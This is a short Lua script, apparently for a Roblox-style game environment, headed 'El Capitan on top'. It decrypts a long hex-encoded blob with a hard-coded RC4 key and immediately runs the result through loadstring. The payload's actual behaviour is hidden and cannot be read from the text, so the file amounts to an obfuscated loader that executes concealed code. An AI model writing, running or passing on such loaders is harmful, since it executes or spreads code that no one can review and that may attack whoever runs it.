--[[ ⚓ El Capitan on top ]]
local k="b84d9c1a610d8998cd3a0e099f1780a9f49469fbe38e7aee3a8d6448f08d284b"
local d="9ef7414a5000a0d6e00e53399050a2d7fcc94cde076b14277747003c2178977274697a842cdf8ffdf7a34ef4f36b8976a88ac2d6674a0cca500a1133913c6659dd051f8ff840cf72f8b1cf8a6ea72008bcac7191fe97c5f27599148c18358de3f778183d1c4f4e2319f9a9f90b22ca82c9b9211894918c114408420d411957740025bc8fdb3c66e30b361f00934594bf614af8e8d8c10636a882a90e576228f29a0d232080e02ce6d0a2f18eab3805a71e1b76b392f7a376be38fe6385bb7ece997a64e8e3c99f75c5d9d4ba1b09544139aace5a87d5c30156deb6752e77dd71d128842a04bbd1e51eb7292e9034ff60149935a0b32aa9711afc037c665745779da30ee72b4c83607dfbdbf7d96f3328aa910803588777eace48bf0c30089088b5bfaca8591d6b58948454003137bd41855d246a2a902543ff7782d2bab5bb14d8d42f2d20d12c80a149fbe2513be35b45496c692091b847e1803774ba747f2fb12d6d3470b4546f32eb3bebf8b96e9ce704cfec2725cb3ebba55d74fa4a640acdbb237f655e617a6f01a4a4851fff4971947af23c3f47f9d755f64684381ccd4dd13e709d6054bad54d7d1fbeb0082754a9915e1dc8f49031489c93053abe13ae6656f27e1d81477ad3b4432e682cd7b7f7b31ac70f1ebc626d829b37b4f49b1c610e"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
